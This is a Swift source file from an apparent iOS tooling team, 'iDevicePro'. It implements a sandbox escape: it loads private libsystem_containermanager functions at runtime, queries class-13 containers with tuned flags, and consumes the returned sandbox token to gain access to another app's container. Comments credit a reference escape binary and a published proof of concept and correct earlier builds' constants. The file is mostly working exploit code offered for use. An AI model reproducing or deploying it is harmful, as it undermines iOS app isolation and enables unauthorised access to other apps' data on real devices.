// ============================================================
// iDevicePro TEAM
// DEVELOPER: SHERZOD99
// ============================================================

import Foundation

/// The `libsystem_containermanager` calls, resolved at runtime.
///
/// The library is private: it has no headers an app can compile against, so
/// every entry point is looked up with `dlsym` and called through a function
/// pointer whose signature is written out here.
///
/// ## The call sequence
///
///     container_query_create()
///     container_query_set_class(query, 13)
///     container_query_set_group_identifiers(query, xpc_string)
///     container_query_operation_set_flags(query, 0x8100000000)
///     container_query_operation_set_part(query, 0)
///     container_query_get_single_result(query)   -> object
///     container_object_get_path(object)          -> path
///     container_copy_sandbox_token(object)       -> char*  (malloc'd)
///     sandbox_extension_consume(token)           -> handle
///     free(token)
///
/// ## What the earlier versions got wrong
///
/// Every constant and every ownership rule below is measured against the
/// reference binary (`FixFMI`, `com.kamui.escape`) and the published class-13
/// PoC (`0xjohnnydev/MobileHouseArrest-PoC`):
///
///   1. `container_query_set_group_identifiers` takes a **single xpc string**,
///      not an array.  The name says "identifiers" plural but the argument is
///      one object; an array matches nothing.
///   2. The flags for class 13 are `0x8100000000`.  `0x900000000` is the
///      class-2 app-data mask, and a wrong mask resolves no result at all -
///      which reads exactly like "no such container".
///   3. The part is `0` for the whole container and `3` for `Library/Caches`.
///      The state file is at `Library/Preferences`, inside the whole container.
///   4. `container_copy_sandbox_token` returns a **malloc'd C string**, not an
///      xpc object.  Releasing it with `xpc_release` corrupts the heap, which is
///      why an earlier build saw the token come back nil.
///   5. The extension is activated by feeding that string to
///      `sandbox_extension_consume`.  The reference does not link
///      `container_object_copy`, `container_object_free` or
///      `container_object_sandbox_extension_activate` at all, so neither does
///      this: the object is borrowed from the query and the extension lives for
///      the life of the process.
struct ContainerManager {

    // MARK: - Types

    private typealias QueryCreate = @convention(c) () -> UnsafeMutableRawPointer?
    private typealias QuerySetClass = @convention(c) (UnsafeMutableRawPointer?, UInt64) -> Void
    private typealias QuerySetIdentifiers = @convention(c) (UnsafeMutableRawPointer?, UnsafeMutableRawPointer?) -> Void
    private typealias QuerySetGroupIdentifiers = @convention(c) (UnsafeMutableRawPointer?, UnsafeMutableRawPointer?) -> Void
    private typealias QuerySetFlags = @convention(c) (UnsafeMutableRawPointer?, UInt64) -> Void
    private typealias QuerySetPart = @convention(c) (UnsafeMutableRawPointer?, UInt64) -> Void
    private typealias QueryGetSingleResult = @convention(c) (UnsafeMutableRawPointer?) -> UnsafeMutableRawPointer?
    private typealias QueryFree = @convention(c) (UnsafeMutableRawPointer?) -> Void
    private typealias QueryGetLastError = @convention(c) (UnsafeMutableRawPointer?) -> UnsafeMutableRawPointer?
    private typealias ErrorGetMessage = @convention(c) (UnsafeMutableRawPointer?) -> UnsafePointer<CChar>?
    private typealias ErrorGetPosix = @convention(c) (UnsafeMutableRawPointer?) -> Int32
    private typealias ObjectGetPath = @convention(c) (UnsafeMutableRawPointer?) -> UnsafePointer<CChar>?
    private typealias CopySandboxToken = @convention(c) (UnsafeMutableRawPointer?) -> UnsafeMutablePointer<CChar>?
    private typealias SandboxConsume = @convention(c) (UnsafePointer<CChar>) -> Int64
    private typealias XPCStringCreate = @convention(c) (UnsafePointer<CChar>) -> UnsafeMutableRawPointer?
    private typealias XPCRelease = @convention(c) (UnsafeMutableRawPointer?) -> Void

    // MARK: - Symbols

    private let queryCreate: QueryCreate
    private let querySetClass: QuerySetClass
    private let querySetIdentifiers: QuerySetIdentifiers
    private let querySetGroupIdentifiers: QuerySetGroupIdentifiers
    private let querySetFlags: QuerySetFlags
    private let querySetPart: QuerySetPart
    private let queryGetSingleResult: QueryGetSingleResult
    private let queryFree: QueryFree
    private let queryGetLastError: QueryGetLastError?
    private let errorGetMessage: ErrorGetMessage?
    private let errorGetPosix: ErrorGetPosix?
    private let objectGetPath: ObjectGetPath
    private let copySandboxToken: CopySandboxToken
    private let sandboxConsume: SandboxConsume
    private let xpcStringCreate: XPCStringCreate
    private let xpcRelease: XPCRelease

    // MARK: - Loading

    /// Load the library and resolve every entry point.
    ///
    /// The error accessors are optional: they exist to explain a refusal, and a
    /// build that lacks them should still be able to try the query.
    init() throws {
        let path = "/usr/lib/system/libsystem_containermanager.dylib"
        guard let handle = dlopen(path, RTLD_NOW) else {
            let reason = dlerror().map { String(cString: $0) } ?? "dlopen returned nil"
            throw ContainerAccess.AccessError.libraryUnavailable(reason)
        }

        func symbol<T>(_ name: String, as type: T.Type) throws -> T {
            guard let pointer = dlsym(handle, name) else {
                throw ContainerAccess.AccessError.symbolMissing(name)
            }
            return unsafeBitCast(pointer, to: T.self)
        }

        func optionalSymbol<T>(_ name: String, as type: T.Type) -> T? {
            guard let pointer = dlsym(handle, name) else { return nil }
            return unsafeBitCast(pointer, to: T.self)
        }

        queryCreate = try symbol("container_query_create", as: QueryCreate.self)
        querySetClass = try symbol("container_query_set_class", as: QuerySetClass.self)
        querySetIdentifiers = try symbol("container_query_set_identifiers", as: QuerySetIdentifiers.self)
        querySetGroupIdentifiers = try symbol("container_query_set_group_identifiers", as: QuerySetGroupIdentifiers.self)
        querySetFlags = try symbol("container_query_operation_set_flags", as: QuerySetFlags.self)
        querySetPart = try symbol("container_query_operation_set_part", as: QuerySetPart.self)
        queryGetSingleResult = try symbol("container_query_get_single_result", as: QueryGetSingleResult.self)
        queryFree = try symbol("container_query_free", as: QueryFree.self)
        objectGetPath = try symbol("container_object_get_path", as: ObjectGetPath.self)
        copySandboxToken = try symbol("container_copy_sandbox_token", as: CopySandboxToken.self)
        sandboxConsume = try symbol("sandbox_extension_consume", as: SandboxConsume.self)
        xpcStringCreate = try symbol("xpc_string_create", as: XPCStringCreate.self)
        xpcRelease = try symbol("xpc_release", as: XPCRelease.self)

        queryGetLastError = optionalSymbol("container_query_get_last_error", as: QueryGetLastError.self)
        errorGetMessage = optionalSymbol("container_error_get_message", as: ErrorGetMessage.self)
        errorGetPosix = optionalSymbol("container_error_get_posix_errno", as: ErrorGetPosix.self)
    }

    // MARK: - Resolve

    /// One container, by class and identifier.
    ///
    /// The returned `Resolved` carries the object handle for diagnostics only:
    /// the extension is not revoked by freeing it, because the reference does
    /// not free it either and the extension outlives the call.
    func resolve(identifier: String, containerClass: ContainerAccess.ContainerClass) throws -> ContainerAccess.Resolved {
        guard let query = queryCreate() else {
            throw ContainerAccess.AccessError.queryFailed("container_query_create returned nil")
        }
        defer { queryFree(query) }

        // Class first: the identifier is resolved against the class the query
        // was given, so setting it afterwards matches nothing.
        querySetClass(query, containerClass.rawValue)

        let string = identifier.withCString { xpcStringCreate($0) }
        guard let string else {
            throw ContainerAccess.AccessError.queryFailed("xpc_string_create returned nil")
        }
        defer { xpcRelease(string) }

        if containerClass.isGroup {
            querySetGroupIdentifiers(query, string)
        } else {
            querySetIdentifiers(query, string)
        }

        // Flags and part are not optional: a query without them resolves no
        // result at all, which reads exactly like "no such container".
        querySetFlags(query, containerClass.flags)
        querySetPart(query, containerClass.part)

        guard let object = queryGetSingleResult(query) else {
            throw ContainerAccess.AccessError.noContainer(identifier + describeLastError(query))
        }

        guard let pathPointer = objectGetPath(object) else {
            throw ContainerAccess.AccessError.noContainer(identifier + " (no path on the result)")
        }
        let path = String(cString: pathPointer)

        // The token is a malloc'd C string, not an xpc object.  It is handed to
        // sandbox_extension_consume and then freed with `free` - releasing a C
        // string with `xpc_release` corrupts the heap, which is why an earlier
        // build saw nil here.
        guard let token = copySandboxToken(object) else {
            throw ContainerAccess.AccessError.tokenFailed("container_copy_sandbox_token returned nil")
        }
        let handle = sandboxConsume(UnsafePointer(token))
        free(token)

        guard handle > 0 else {
            throw ContainerAccess.AccessError.tokenFailed("sandbox_extension_consume returned \(handle)")
        }

        return ContainerAccess.Resolved(path: path,
                                        containerClass: containerClass,
                                        extended: true,
                                        handle: object)
    }

    // MARK: - Release

    /// Nothing to release.
    ///
    /// The container object is owned by the query and freed with it, and the
    /// sandbox extension stays valid for the life of the process.  The reference
    /// does the same: it never frees the object, and its extension outlives the
    /// call.
    func release(_ resolved: ContainerAccess.Resolved) {}

    // MARK: - Diagnostics

    /// The query's own error, as a suffix for the failure message.
    ///
    /// Empty when the library does not export the accessors, so the message
    /// degrades to what it was rather than to a wrong reason.
    private func describeLastError(_ query: UnsafeMutableRawPointer) -> String {
        guard let queryGetLastError, let error = queryGetLastError(query) else { return "" }
        var parts: [String] = []
        if let errorGetMessage, let message = errorGetMessage(error) {
            parts.append(String(cString: message))
        }
        if let errorGetPosix {
            let code = errorGetPosix(error)
            if code != 0 { parts.append("posix \(code)") }
        }
        return parts.isEmpty ? "" : " (" + parts.joined(separator: ", ") + ")"
    }
}

// ============================================================
// iDevicePro TEAM DEVELOPER (SHERZOD99)
// ============================================================
